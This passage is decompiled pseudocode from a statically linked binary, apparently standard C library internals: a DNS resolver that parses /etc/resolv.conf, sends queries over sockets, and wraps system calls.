                    if ((9UL >> (*(byte *)(*plVar36 + 3) & 0xf) & 1) == 0) goto LAB_004078d0;
                    *(uint *)ppuVar40 = uVar19;
                    syscall();
                    *(uint *)ppuVar32 = 0xffffffff;
                  }
                }
              }
              ppuVar32 = ppuVar32 + 1;
              ppuVar40 = (ushort **)((long)ppuVar40 + 4);
              piVar12 = piVar12 + 1;
              puVar39 = puVar39 + 1;
              plVar36 = plVar36 + 1;
            } while (ppuVar14 != ppuVar32);
            uVar19 = (uint)local_1d8;
            *(undefined8 *)(puVar26 + lVar17 + -8) = 0x4082c1;
            ppuVar15 = (undefined2 **)FUN_004071c0();
            puVar38 = local_258;
          } while ((ulong)((long)ppuVar15 - (long)local_268) < local_260);
        }
        local_1a0 = CONCAT44(local_1a0._4_4_,uVar19);
        *(undefined8 *)(puVar26 + lVar17 + -8) = 0x4078bd;
        FUN_0040e4f0(puVar38,1);
        if ((int)(uint)local_1a0 < 1) {
          uVar13 = 0;
        }
        else {
LAB_004078e4:
          ppuVar32 = local_208;
          do {
            if ((int)*(uint *)ppuVar32 < 0) {
              *(uint *)ppuVar32 = 0;
            }
            ppuVar32 = (ushort **)((long)ppuVar32 + 4);
          } while ((ushort **)(local_238 + (long)local_208) != ppuVar32);
          uVar13 = 0;
        }
        goto LAB_004075d0;
      }
      *(undefined8 *)(puVar26 + lVar17 + -8) = 0x4085a9;
      FUN_0040e730(local_1a8);
    }
  }
  else {
    puVar23 = (undefined4 *)((long)&local_98 + 4);
    local_22c = 2;
    local_1a4 = 0x10;
    iVar8 = *param_7;
    puVar35 = puVar23;
    piVar12 = param_7 + 2;
    uVar19 = 0;
    while( true ) {
      if (iVar8 == 2) {
        *(undefined8 *)(puVar26 + lVar17 + -8) = 0x40750d;
        FUN_0040e220(puVar35,piVar12,4);
        *(undefined8 *)(puVar26 + lVar17 + -8) = 0x407517;
        uVar7 = FUN_00405640(0x35);
        *(undefined2 *)((long)puVar35 + -2) = uVar7;
        *(undefined2 *)(puVar35 + -1) = 2;
      }
      else {
        *(undefined8 *)(puVar26 + lVar17 + -8) = 0x4074aa;
        FUN_0040e220(puVar35 + 1,piVar12,0x10);
        *(undefined8 *)(puVar26 + lVar17 + -8) = 0x4074b4;
        uVar7 = FUN_00405640(0x35);
        local_22c = 10;
        *(undefined2 *)((long)puVar35 + -2) = uVar7;
        local_1a4 = 0x1c;
        puVar35[5] = piVar12[-1];
        *(undefined2 *)(puVar35 + -1) = 10;
      }
      iVar8 = local_22c;
      local_1f4 = uVar19 + 1;
      puVar35 = puVar35 + 7;
      if ((uint)param_7[0x15] <= local_1f4) break;
      iVar8 = piVar12[5];
      piVar12 = piVar12 + 7;
      uVar19 = local_1f4;
    }
    local_1b0 = CONCAT44(local_1b0._4_4_,local_1a8);
    *(undefined8 *)(puVar26 + lVar17 + -8) = 0x40756d;
    local_1a8 = FUN_00408d00(local_22c,0x80802,0);
    if (-1 < (int)local_1a8) {
LAB_00408349:
      if (iVar8 != 10) goto LAB_00407635;
      local_128._0_4_ = 0;
      *(undefined8 *)(puVar26 + lVar17 + -8) = 0x408384;
      FUN_00408cd0(local_1a8,0x29,0x1a,&local_128,4);
      uVar31 = (int)local_1b0;
      puVar35 = puVar23 + (long)(int)local_1f4 * 7;
      do {
        if (*(short *)(puVar23 + -1) == 2) {
          *(undefined8 *)(puVar26 + lVar17 + -8) = 0x4083b8;
          FUN_0040e220(puVar23 + 4,puVar23,4);
          *(undefined8 *)(puVar26 + lVar17 + -8) = 0x4083cd;
          FUN_0040e220(puVar23 + 1,&DAT_00413f28,0xc);
          *(undefined2 *)(puVar23 + -1) = 10;
          *puVar23 = 0;
          puVar23[5] = 0;
        }
        puVar23 = puVar23 + 7;
      } while (puVar35 != puVar23);
      local_22c = 10;
      local_d8 = 10;
      goto LAB_00407651;
    }
    if (iVar8 != 10) {
      if ((int)local_1a8 < 0) goto LAB_00407635;
      goto LAB_00408349;
    }
    local_1a4 = (int)local_1b0;
    *(undefined8 *)(puVar26 + lVar17 + -8) = 0x40759f;
    piVar12 = (int *)FUN_00402840();
    if (*piVar12 == 0x61) {
      uVar20 = 0;
      if (param_7[(long)(int)local_1f4 * 7] == 10) {
        uVar34 = 0;
        do {
          uVar20 = uVar34 + 1;
          if (uVar34 == uVar19) goto LAB_004084d6;
          uVar34 = 2;
        } while (uVar20 != uVar19);
        uVar20 = 2;
      }
LAB_004084d6:
      if (local_1f4 == uVar20) goto LAB_004075bd;
      local_1b0 = CONCAT44(local_1b0._4_4_,local_1a4);
      *(undefined8 *)(puVar26 + lVar17 + -8) = 0x4084fa;
      local_1a8 = FUN_00408d00(2,0x80802,0);
      local_22c = 2;
      local_22c._0_2_ = 2;
      local_1a4 = 0x10;
      uVar31 = (int)local_1b0;
      goto LAB_0040763c;
    }
    local_d8 = 10;
  }
LAB_004075bd:
  *(undefined8 *)(puVar26 + lVar17 + -8) = 0x4075ca;
  FUN_0040e5c0(local_190,0);
  uVar13 = 0xffffffff;
LAB_004075d0:
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    *(undefined8 *)(puVar26 + lVar17 + -8) = 0x40859e;
    FUN_004027a0();
  }
  return uVar13;
  while( true ) {
    uVar20 = uVar20 + 1;
    puVar22 = puVar22 + 1;
    if ((uint)local_1c0 == uVar20) break;
LAB_00407af0:
    if (((char)**local_210 == *(char *)*puVar22) &&
       (*(char *)((long)*local_210 + 1) == ((char *)*puVar22)[1])) goto LAB_00407b02;
  }
  goto LAB_00407958;
LAB_00407b02:
  if ((uint)local_1c0 == uVar20) goto LAB_00407958;
  ppuVar32 = (ushort **)(long)(int)uVar20;
  puVar3 = (uint *)((long)local_208 + (long)ppuVar32 * 4);
  if (*puVar3 != 0) goto LAB_00407958;
  bVar30 = *(byte *)((long)*local_210 + 3) & 0xf;
  if (bVar30 == 2) {
    if (local_27c != 0) {
      iVar8 = local_250[(long)ppuVar32];
      local_27c = local_27c + -1;
      uVar13 = local_200[(long)ppuVar32];
      *(undefined8 *)(puVar26 + lVar17 + -8) = 0x408334;
      FUN_00408c90(local_1a8,uVar13,(long)iVar8,0x4000,
                   (uint *)((long)local_1b8 + (long)(int)uVar34 * 0x1c),local_1a4);
    }
    goto LAB_00407958;
  }
  if ((0xfffffffffffffff6U >> bVar30 & 1) != 0) goto LAB_00407958;
  ppuVar40 = (ushort **)((long)ppuVar32 * 8);
  *puVar3 = (uint)local_218;
  ppuVar14 = (ushort **)(local_1d0 + (long)ppuVar32);
  local_1c0 = ppuVar40;
  if ((uint)local_1a0 == uVar20) {
    uVar11 = local_1a0 & 0xffffffff;
    uVar31 = 0;
    ppuVar33 = ppuVar32;
    if ((int)(uint)local_1a0 < (int)(uint)local_1c0) {
      puVar16 = (uint *)((long)local_208 + local_1e8 * 4);
      do {
        if (*puVar16 == 0) {
          local_1a0 = CONCAT44(local_1a0._4_4_,(int)uVar11);
          goto LAB_00407bb3;
        }
        uVar20 = (int)uVar11 + 1;
        uVar11 = (ulong)uVar20;
        puVar16 = puVar16 + 1;
      } while ((uint)local_1c0 != uVar20);
      local_1a0 = CONCAT44(local_1a0._4_4_,uVar20);
      goto LAB_00408410;
    }
  }
  else {
    puVar39 = *ppuVar14;
    puVar1 = *local_210;
    local_1e8 = local_1e8 & 0xffffffff00000000;
    *(undefined8 *)(puVar26 + lVar17 + -8) = 0x407b9e;
    local_210 = ppuVar32;
    local_1c8 = ppuVar14;
    FUN_0040e220(puVar39,puVar1,(long)(int)(uint)local_218);
    ppuVar14 = local_1c8;
    ppuVar33 = local_210;
    uVar31 = (undefined4)local_1e8;
LAB_00407bb3:
    ppuVar40 = local_1c0;
    if ((uint)local_1a0 == uVar19) {
LAB_00408410:
      *(undefined2 *)((long)local_278 + 4) = 0;
      ppuVar40 = local_1c0;
    }
  }
  local_1c0 = ppuVar40;
  if ((((*ppuVar14)[1] & 2) == 0) && ((local_138 & 0x20) == 0)) goto LAB_00407958;
  *puVar3 = 0xffffffff;
  local_1e8 = CONCAT44(local_1e8._4_4_,uVar31);
  *(undefined8 *)(puVar26 + lVar17 + -8) = 0x407bf7;
  local_1c8 = ppuVar33;
  FUN_0040e5c0(1,0);
  uStack_11c = 0;
  local_a8 = (ushort *)local_200[(long)local_1c8];
  iVar8 = local_250[(long)ppuVar32];
  uStack_10c = 0;
  uStack_108 = 0;
  uVar18 = *(ushort *)(local_250 + (long)ppuVar32);
  uStack_100 = 0;
  uStack_fc = 0;
  local_f8 = 0;
  local_210 = (ushort **)CONCAT44(local_210._4_4_,iVar8);
  puVar23 = (undefined4 *)((long)local_1c0 + (long)local_220);
  local_42 = uVar18 << 8 | uVar18 >> 8;
  puVar3 = (uint *)((long)local_1b8 + (long)(int)uVar34 * 0x1c);
  uStack_120 = local_1a4;
  local_b8 = &local_42;
  local_a0 = (ulong)iVar8;
  ppuStack_118 = &local_b8;
  local_b0 = 2;
  uStack_110 = 2;
  *(undefined8 *)(puVar26 + lVar17 + -8) = 0x407cc0;
  local_128 = puVar3;
  uVar10 = FUN_00408d00(local_22c,0x80801,0);
  *puVar23 = uVar10;
  *(undefined2 *)(puVar23 + 1) = 4;
  local_18c = 1;
  *(undefined8 *)(puVar26 + lVar17 + -8) = 0x407cf8;
  iVar8 = FUN_00408cd0(uVar10,6,0x1e,&local_18c,4);
  ppuVar32 = local_1c8;
  uVar31 = (undefined4)local_1e8;
  if (iVar8 == 0) {
    local_1c0 = (ushort **)CONCAT44(local_1c0._4_4_,(undefined4)local_1e8);
    *(undefined8 *)(puVar26 + lVar17 + -8) = 0x407d2c;
    iVar8 = FUN_00408b00(uVar10,&local_128,0x20004000);
    uVar31 = (uint)local_1c0;
    if (iVar8 == (int)local_210 + 2) {
      *(undefined2 *)(puVar23 + 1) = 1;
    }
    if (iVar8 < 0) {
      local_1c0 = local_1c8;
      local_1c8 = (ushort **)CONCAT44(local_1c8._4_4_,uVar31);
      *(undefined8 *)(puVar26 + lVar17 + -8) = 0x407d72;
      piVar12 = (int *)FUN_00402840();
      ppuVar32 = local_1c0;
      uVar31 = (int)local_1c8;
      if (*piVar12 != 0x73) goto LAB_00407d89;
      iVar8 = 0;
      local_1c8 = local_1c0;
    }
    local_1c0 = (ushort **)CONCAT44(local_1c0._4_4_,iVar8);
  }
  else {
LAB_00407d89:
    local_1c0 = (ushort **)CONCAT44(local_1c0._4_4_,uVar31);
    *(undefined8 *)(puVar26 + lVar17 + -8) = 0x407da8;
    local_1c8 = ppuVar32;
    iVar8 = FUN_00404fd0(uVar10,puVar3,local_1a4);
    if (iVar8 != 0) {
      *(undefined8 *)(puVar26 + lVar17 + -8) = 0x407dcd;
      piVar12 = (int *)FUN_00402840();
      if (*piVar12 != 0x73) {
        *(undefined8 *)(puVar26 + lVar17 + -8) = 0x408581;
        FUN_0040e730(uVar10);
        *puVar23 = 0xffffffff;
        *(undefined8 *)(puVar26 + lVar17 + -8) = 0x408594;
        FUN_0040e5c0(local_190,0);
LAB_00407958:
        if ((int)uVar19 <= (int)(uint)local_1a0) goto LAB_00407e40;
        goto LAB_00407965;
      }
    }
  }
  *(undefined8 *)(puVar26 + lVar17 + -8) = 0x407dff;
  FUN_0040e5c0(local_190,0);
  *(uint *)(local_1f0 + (long)local_1c8 * 4) = (uint)local_1c0;
  local_288[(long)local_1c8] = 0;
  if ((int)uVar19 <= (int)(uint)local_1a0) goto LAB_00407e40;
  goto LAB_00407965;
}

// ---- FUN_004085c0 @ 004085c0 ----

undefined8 FUN_004085c0(long param_1,undefined1 *param_2,ulong param_3)

{
  byte bVar1;
  bool bVar2;
  bool bVar3;
  char cVar4;
  int iVar5;
  uint uVar6;
  byte *pbVar7;
  long lVar8;
  ulong uVar9;
  uint *puVar10;
  undefined8 uVar11;
  uint uVar12;
  char *pcVar13;
  char *pcVar14;
  int iVar15;
  long in_FS_OFFSET;
  char *local_350;
  char *local_340;
  undefined1 local_338 [240];
  undefined1 local_248 [6];
  char local_242;
  char local_241;
  char local_240 [4];
  char local_23c [244];
  undefined1 local_148 [264];
  long local_40;
  
  uVar11 = DAT_00413f38;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  *(undefined4 *)(param_1 + 0x60) = 5;
  *(undefined8 *)(param_1 + 0x58) = uVar11;
  if (param_2 != (undefined1 *)0x0) {
    *param_2 = 0;
  }
  iVar15 = 0;
  pbVar7 = (byte *)FUN_00409200("/etc/resolv.conf",local_338,local_148,0x100);
  if (pbVar7 == (byte *)0x0) {
    puVar10 = (uint *)FUN_00402840();
    if ((0x14 < *puVar10) || ((0x102004UL >> ((ulong)*puVar10 & 0x3f) & 1) == 0)) {
      uVar11 = 0xffffffff;
      goto LAB_004088db;
    }
LAB_0040891f:
    iVar15 = 1;
    FUN_004104d0(param_1,"127.0.0.1",0);
  }
  else {
LAB_00408640:
    lVar8 = FUN_00409420(local_248,0x100,pbVar7);
    if (lVar8 != 0) {
      lVar8 = FUN_0040d820(local_248,10);
      if ((lVar8 == 0) && ((*pbVar7 & 0x10) == 0)) {
        do {
          iVar5 = FUN_004098d0(pbVar7);
          if (iVar5 == 10) break;
        } while (iVar5 != -1);
      }
      else {
        iVar5 = FUN_0040dbb0(local_248,"options",7);
        if ((iVar5 == 0) && (((int)local_241 - 9U < 5 || (local_241 == ' ')))) {
          lVar8 = FUN_0040e0c0(local_248,"ndots:");
          if ((lVar8 != 0) &&
             (((int)*(char *)(lVar8 + 6) - 0x30U < 10 &&
              (uVar9 = FUN_0040cfb0((char *)(lVar8 + 6),&local_340,10),
              local_340 != (char *)(lVar8 + 6))))) {
            if (0xf < uVar9) {
              uVar9 = 0xf;
            }
            *(int *)(param_1 + 0x5c) = (int)uVar9;
          }
          lVar8 = FUN_0040e0c0(local_248,"attempts:");
          if (((lVar8 != 0) && ((int)*(char *)(lVar8 + 9) - 0x30U < 10)) &&
             (uVar9 = FUN_0040cfb0((char *)(lVar8 + 9),&local_340,10),
             local_340 != (char *)(lVar8 + 9))) {
            if (10 < uVar9) {
              uVar9 = 10;
            }
            *(int *)(param_1 + 0x58) = (int)uVar9;
          }
          lVar8 = FUN_0040e0c0(local_248,"timeout:");
          if (((lVar8 != 0) &&
              (((byte)(*(char *)(lVar8 + 8) - 0x30U) < 10 || (*(char *)(lVar8 + 8) == '.')))) &&
             (uVar9 = FUN_0040cfb0((char *)(lVar8 + 8),&local_340,10),
             local_340 != (char *)(lVar8 + 8))) {
            if (0x3c < uVar9) {
              uVar9 = 0x3c;
            }
            *(int *)(param_1 + 0x60) = (int)uVar9;
          }
        }
        else {
          iVar5 = FUN_0040dbb0(local_248,"nameserver",10);
          if ((iVar5 == 0) && (bVar2 = (int)local_240[2] - 9U < 5, bVar2 || local_240[2] == ' ')) {
            if (iVar15 < 3) {
              uVar12 = (uint)local_240[3];
              pcVar14 = local_240 + 3;
              if (4 < uVar12 - 9) goto LAB_00408733;
              do {
                do {
                  uVar12 = (uint)pcVar14[1];
                  pcVar14 = pcVar14 + 1;
                } while (uVar12 - 9 < 5);
LAB_00408733:
              } while ((char)uVar12 == ' ');
              pcVar13 = pcVar14;
              uVar6 = uVar12;
              local_340 = pcVar14;
              bVar3 = false;
              if ((char)uVar12 != '\0') {
                while ((4 < uVar12 - 9 && ((char)uVar6 != ' '))) {
                  bVar1 = pcVar13[1];
                  uVar6 = (uint)bVar1;
                  pcVar13 = pcVar13 + 1;
                  local_340 = pcVar13;
                  if (bVar1 == 0) goto LAB_00408783;
                  uVar12 = (uint)(char)bVar1;
                  local_350 = pcVar13;
                  bVar3 = bVar2 || local_240[2] == ' ';
                }
                local_340 = pcVar14;
                if (bVar3) {
                  local_340 = local_350;
                }
              }
LAB_00408783:
              *pcVar13 = '\0';
              iVar5 = FUN_004104d0((long)iVar15 * 0x1c + param_1,pcVar14,0);
              iVar15 = iVar15 + (uint)(0 < iVar5);
            }
          }
          else if (((param_2 != (undefined1 *)0x0) &&
                   ((iVar5 = FUN_0040dbb0(local_248,"domain",6), iVar5 == 0 ||
                    (iVar5 = FUN_0040dbb0(local_248,"search",6), iVar5 == 0)))) &&
                  (((int)local_242 - 9U < 5 || (local_242 == ' ')))) {
            pcVar14 = &local_241;
            cVar4 = local_241;
            if (4 < (int)local_241 - 9U) goto LAB_00408832;
            do {
              do {
                cVar4 = pcVar14[1];
                pcVar14 = pcVar14 + 1;
              } while ((int)cVar4 - 9U < 5);
LAB_00408832:
            } while (cVar4 == ' ');
            uVar9 = FUN_0040da80(pcVar14);
            if (uVar9 < param_3) {
              FUN_0040e220(param_2,pcVar14,uVar9 + 1);
            }
          }
        }
      }
      goto LAB_00408640;
    }
    FUN_004091f0(pbVar7);
    if (iVar15 == 0) goto LAB_0040891f;
  }
  *(int *)(param_1 + 0x54) = iVar15;
  uVar11 = 0;
LAB_004088db:
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004027a0();
  }
  return uVar11;
}

// ---- FUN_00408ae0 @ 00408ae0 ----

void FUN_00408ae0(void)

{
  FUN_00408c90();
  return;
}

// ---- FUN_00408b00 @ 00408b00 ----

undefined8 FUN_00408b00(int param_1,undefined8 *param_2,int param_3)

{
  uint uVar1;
  ulong uVar2;
  undefined8 uVar3;
  undefined4 *puVar4;
  uint *puVar5;
  undefined8 *puVar6;
  long in_FS_OFFSET;
  undefined8 local_478;
  undefined8 uStack_470;
  undefined8 local_468;
  ulong uStack_460;
  uint *local_458;
  ulong uStack_450;
  undefined8 local_448;
  uint local_438 [266];
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  if (param_2 == (undefined8 *)0x0) {
    puVar6 = (undefined8 *)0x0;
  }
  else {
    local_478 = *param_2;
    uStack_470 = param_2[1];
    local_448 = param_2[6];
    local_468 = param_2[2];
    local_458 = (uint *)param_2[4];
    uStack_460 = param_2[3] & 0xffffffff;
    uStack_450._0_4_ = (uint)param_2[5];
    uVar1 = (uint)uStack_450;
    uStack_450 = param_2[5] & 0xffffffff;
    if (uVar1 != 0) {
      if (0x420 < uVar1) {
        puVar4 = (undefined4 *)FUN_00402840();
        *puVar4 = 0xc;
        uVar3 = 0xffffffffffffffff;
        goto LAB_00408c5a;
      }
      FUN_0040e220(local_438,local_458);
      puVar5 = local_438;
      local_458 = local_438;
      if (0xf < (uint)uStack_450) {
        while( true ) {
          puVar5[1] = 0;
          if ((*puVar5 < 0x10) ||
             (uVar2 = (ulong)*puVar5 + 7 & 0xfffffffffffffff8,
             (long)local_438 + ((uStack_450 & 0xffffffff) - (long)puVar5) <= uVar2 + 0x10)) break;
          puVar5 = (uint *)((long)puVar5 + uVar2);
        }
      }
    }
    puVar6 = &local_478;
  }
  uVar3 = thunk_FUN_0040e470(0x2e,(long)param_1,puVar6,(long)param_3,0,0,0);
  uVar3 = FUN_00402b60(uVar3);
LAB_00408c5a:
  if (local_10 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar3;
  }
  FUN_004027a0();
}

// ---- FUN_00408c90 @ 00408c90 ----

void FUN_00408c90(int param_1,undefined8 param_2,undefined8 param_3,int param_4,undefined8 param_5)

{
  undefined8 uVar1;
  
  uVar1 = thunk_FUN_0040e470(0x2c,(long)param_1,param_2,param_3,(long)param_4,param_5);
  FUN_00402b60(uVar1);
  return;
}

// ---- FUN_00408cd0 @ 00408cd0 ----

void FUN_00408cd0(undefined8 param_1,int param_2,int param_3,undefined8 param_4,undefined4 param_5)

{
  syscall();
  FUN_00402b60(0x36,(long)param_2,(long)param_3,param_4,param_5,0);
  return;
}

// ---- FUN_00408d00 @ 00408d00 ----
void FUN_00408d00(undefined8 param_1,int param_2,int param_3,undefined8 param_4)

{
  syscall();
  FUN_00402b60(0x29,(long)param_2,(long)param_3,param_4,0x29,0);
  return;
}

// ---- FUN_00408dd0 @ 00408dd0 ----

void FUN_00408dd0(void)

{
  syscall();
  FUN_00402b60(0x3b);
  return;
}

// ---- FUN_00408df0 @ 00408df0 ----
undefined8 FUN_00408df0(void)

{
  long lVar1;
  undefined8 uVar2;
  long in_FS_OFFSET;
  
  lVar1 = *(long *)(in_FS_OFFSET + 0x28);
  syscall();
  uVar2 = FUN_00402b60(0x142,"");
  if (lVar1 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004027a0();
  }
  return uVar2;
}

// ---- FUN_00408ea0 @ 00408ea0 ----

void FUN_00408ea0(void)

{
  return;
}

// ---- FUN_00408eb0 @ 00408eb0 ----

void FUN_00408eb0(void)

{
  return;
}

// ---- FUN_00408ec0 @ 00408ec0 ----

int FUN_00408ec0(void)

{
  long lVar1;
  long lVar2;
  int iVar3;
  undefined4 *puVar4;
  undefined **ppuVar5;
  undefined4 *puVar6;
  undefined **ppuVar7;
  long *in_FS_OFFSET;
  bool bVar8;
  undefined4 local_d4;
  undefined1 local_c8 [136];
  long local_40;
  
  local_40 = in_FS_OFFSET[5];
  FUN_00408ea0(0xffffffff);
  FUN_00409170(local_c8);
  if (DAT_00416163 < '\x01') {
    iVar3 = FUN_00410830();
    puVar4 = (undefined4 *)FUN_00402840();
    bVar8 = iVar3 == 0;
    local_d4 = *puVar4;
  }
  else {
    ppuVar7 = &PTR_DAT_00415f80;
    FUN_00408ea0(0xffffffff);
    ppuVar5 = &PTR_DAT_00415f80;
    FUN_00408ea0(0xffffffff);
    FUN_00408ea0(0xffffffff);
    FUN_0040e4b0();
    do {
      if (*(long *)*ppuVar5 != 0) {
        FUN_0040e340();
      }
      ppuVar5 = ppuVar5 + 1;
    } while (ppuVar5 != &PTR_DAT_00415fd0);
    FUN_004032b0(0xffffffff);
    FUN_00408eb0();
    lVar1 = *in_FS_OFFSET;
    lVar2 = *(long *)(lVar1 + 0x18);
    iVar3 = FUN_00410830();
    puVar4 = (undefined4 *)FUN_00402840();
    local_d4 = *puVar4;
    puVar6 = DAT_00413f50;
    if (iVar3 == 0) {
      for (; DAT_00413f50 = puVar6, lVar1 != lVar2; lVar2 = *(long *)(lVar2 + 0x18)) {
        *(undefined4 *)(lVar2 + 0x30) = 0xffffffff;
        puVar6 = DAT_00413f50;
      }
      if (puVar6 != (undefined4 *)0x0) {
        *puVar6 = 0;
        puVar6[1] = 0;
      }
    }
    FUN_00408eb0();
    bVar8 = iVar3 == 0;
    FUN_004032b0(bVar8);
    do {
      while (puVar6 = *(undefined4 **)*ppuVar7, puVar6 != (undefined4 *)0x0) {
        if (iVar3 == 0) {
          do {
            ppuVar7 = ppuVar7 + 1;
            *puVar6 = 0;
            if (ppuVar7 == &PTR_DAT_00415fd0) goto LAB_004090b2;
            puVar6 = *(undefined4 **)*ppuVar7;
          } while (puVar6 != (undefined4 *)0x0);
          break;
        }
        do {
          ppuVar5 = ppuVar7;
          FUN_0040e420();
          ppuVar7 = ppuVar5 + 1;
          if (ppuVar7 == &PTR_DAT_00415fd0) goto LAB_004090b2;
        } while (*(long *)*ppuVar7 != 0);
        ppuVar7 = ppuVar5 + 2;
        if (ppuVar7 == &PTR_DAT_00415fd0) goto LAB_004090b2;
      }
      ppuVar7 = ppuVar7 + 1;
    } while (ppuVar7 != &PTR_DAT_00415fd0);
LAB_004090b2:
    FUN_0040e4c0();
    if (iVar3 != 0) {
      FUN_00408ea0(0);
    }
    FUN_00408ea0(bVar8);
    FUN_00408ea0(bVar8);
  }
  FUN_00409190(local_c8);
  FUN_00408ea0(bVar8);
  if (iVar3 < 0) {
    *puVar4 = local_d4;
  }
  if (local_40 != in_FS_OFFSET[5]) {
    FUN_004027a0();
  }
  return iVar3;
}

// ---- FUN_00409110 @ 00409110 ----

void FUN_00409110(undefined8 param_1,undefined8 param_2,int param_3)

{
  undefined8 uVar1;
  
  uVar1 = thunk_FUN_0040e470(7,param_1,param_2,(long)param_3,0,0,0);
  FUN_00402b60(uVar1);
  return;
}

// ---- FUN_00409150 @ 00409150 ----

undefined1  [16] FUN_00409150(undefined8 param_1)

{
  undefined1 auVar1 [16];
  
  syscall();
  auVar1._8_8_ = param_1;
  auVar1._0_8_ = 0xe;
  return auVar1;
}

// ---- FUN_00409170 @ 00409170 ----

undefined1  [16] FUN_00409170(undefined8 param_1)

{
  undefined1 auVar1 [16];
  
  syscall();
  auVar1._8_8_ = param_1;
  auVar1._0_8_ = 0xe;
  return auVar1;
}

// ---- FUN_00409190 @ 00409190 ----

undefined1  [16] FUN_00409190(void)

{
  syscall();
  return ZEXT816(0xe);
}

// ---- FUN_004091b0 @ 004091b0 ----

void FUN_004091b0(undefined8 param_1,undefined4 param_2)

{
  syscall();
  FUN_00402b60(0x5a,param_2);
  return;
}

// ---- FUN_004091d0 @ 004091d0 ----

void FUN_004091d0(undefined8 param_1,undefined4 param_2)

{
  syscall();
  FUN_00402b60(0x53,param_2);
  return;
}

// ---- FUN_004091f0 @ 004091f0 ----

void FUN_004091f0(long param_1)

{
  (**(code **)(param_1 + 0x18))();
  return;
}

// ---- FUN_00409200 @ 00409200 ----

undefined1  [16] FUN_00409200(undefined8 param_1,undefined4 *param_2,long param_3,long param_4)

{
  undefined1 auVar1 [16];
  int iVar2;
  ulong extraout_RDX;
  undefined1 auVar3 [16];
  
  FUN_0040e277(param_2,0,0xe8);
  syscall();
  iVar2 = FUN_00402b60(2,0x88000);
  param_2[0x1e] = iVar2;
  if (-1 < iVar2) {
    syscall();
    *param_2 = 9;
    *(undefined1 **)(param_2 + 0x10) = &LAB_00409310;
    *(undefined1 **)(param_2 + 0x14) = &LAB_00409410;
    *(undefined1 **)(param_2 + 6) = &LAB_004092e0;
    *(long *)(param_2 + 0x16) = param_3 + 8;
    *(long *)(param_2 + 0x18) = param_4 + -8;
    param_2[0x23] = 0xffffffff;
    auVar3._8_8_ = 1;
    auVar3._0_8_ = param_2;
    return auVar3;
  }
  auVar1._8_8_ = 0;
  auVar1._0_8_ = extraout_RDX;
  return auVar1 << 0x40;
}

// ---- FUN_004092d0 @ 004092d0 ----

undefined4 FUN_004092d0(undefined4 param_1)

{
  return param_1;
}

// ---- FUN_00409420 @ 00409420 ----

char * FUN_00409420(char *param_1,int param_2,byte *param_3)

{
  uint uVar1;
  long lVar2;
  ulong uVar3;
  char *pcVar4;
  byte *pbVar5;
  ulong uVar6;
  long lVar7;
  char *pcVar8;
  int local_40;
  
  if (*(int *)(param_3 + 0x8c) < 0) {
    local_40 = 0;
    if (param_2 < 2) {
      *(uint *)(param_3 + 0x88) = *(uint *)(param_3 + 0x88) - 1 | *(uint *)(param_3 + 0x88);
LAB_00409591:
      if (param_2 != 1) {
        return (char *)0x0;
      }
      *param_1 = '\0';
      return param_1;
    }
  }
  else {
    local_40 = FUN_004108b0(param_3);
    if (param_2 < 2) {
      *(uint *)(param_3 + 0x88) = *(uint *)(param_3 + 0x88) - 1 | *(uint *)(param_3 + 0x88);
      if (local_40 != 0) {
        FUN_00410970(param_3);
      }
      goto LAB_00409591;
    }
  }
  lVar7 = *(long *)(param_3 + 8);
  lVar2 = *(long *)(param_3 + 0x10);
  param_2 = param_2 + -1;
  pcVar8 = param_1;
  if (lVar7 == lVar2) goto LAB_00409568;
  while( true ) {
    lVar2 = FUN_0040d080(lVar7,10,lVar2 - lVar7);
    lVar7 = *(long *)(param_3 + 8);
    uVar3 = (ulong)param_2;
    if (lVar2 != 0) break;
    uVar6 = *(long *)(param_3 + 0x10) - lVar7;
    if (uVar3 < (ulong)(*(long *)(param_3 + 0x10) - lVar7)) {
      uVar6 = uVar3;
    }
    FUN_0040e220(pcVar8,lVar7,uVar6);
    pcVar8 = pcVar8 + uVar6;
    pbVar5 = (byte *)(*(long *)(param_3 + 8) + uVar6);
    *(byte **)(param_3 + 8) = pbVar5;
    param_2 = param_2 - (int)uVar6;
    if (param_2 == 0) goto LAB_004094bc;
    if (pbVar5 == *(byte **)(param_3 + 0x10)) goto LAB_00409568;
    *(byte **)(param_3 + 8) = pbVar5 + 1;
    uVar1 = (uint)*pbVar5;
    while( true ) {
      *pcVar8 = (char)uVar1;
      pcVar8 = pcVar8 + 1;
      if (((char)uVar1 == '\n') || (param_2 = param_2 + -1, param_2 == 0)) goto LAB_004094bc;
      lVar7 = *(long *)(param_3 + 8);
      lVar2 = *(long *)(param_3 + 0x10);
      if (lVar7 != lVar2) break;
LAB_00409568:
      uVar1 = FUN_00410bf0(param_3);
      if ((int)uVar1 < 0) {
        pcVar4 = (char *)0x0;
        if ((param_1 == pcVar8) || ((*param_3 & 0x10) == 0)) goto LAB_004094c9;
        goto LAB_004094bc;
      }
    }
  }
  uVar6 = (lVar2 - lVar7) + 1;
  if (uVar3 <= uVar6) {
    uVar6 = uVar3;
  }
  FUN_0040e220(pcVar8);
  *(ulong *)(param_3 + 8) = *(long *)(param_3 + 8) + uVar6;
  pcVar8 = pcVar8 + uVar6;
LAB_004094bc:
  pcVar4 = param_1;
  if (param_1 != (char *)0x0) {
    *pcVar8 = '\0';
  }
LAB_004094c9:
  if (local_40 == 0) {
    return pcVar4;
  }
  FUN_00410970(param_3);
  return pcVar4;
}

// ---- FUN_00409610 @ 00409610 ----

void FUN_00409610(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4,
                 undefined8 param_5,undefined8 param_6,undefined8 param_7,undefined8 param_8,
                 undefined8 param_9,undefined8 param_10,undefined8 param_11,undefined8 param_12,
                 undefined8 param_13,undefined8 param_14)

{
  char in_AL;
  long in_FS_OFFSET;
  undefined4 local_d8;
  undefined4 local_d4;
  undefined1 *local_d0;
  undefined1 *local_c8;
  long local_c0;
  undefined1 local_b8 [16];
  undefined8 local_a8;
  undefined8 local_a0;
  undefined8 local_98;
  undefined8 local_90;
  undefined8 local_88;
  undefined8 local_78;
  undefined8 local_68;
  undefined8 local_58;
  undefined8 local_48;
  undefined8 local_38;
  undefined8 local_28;
  undefined8 local_18;
  
  if (in_AL != '\0') {
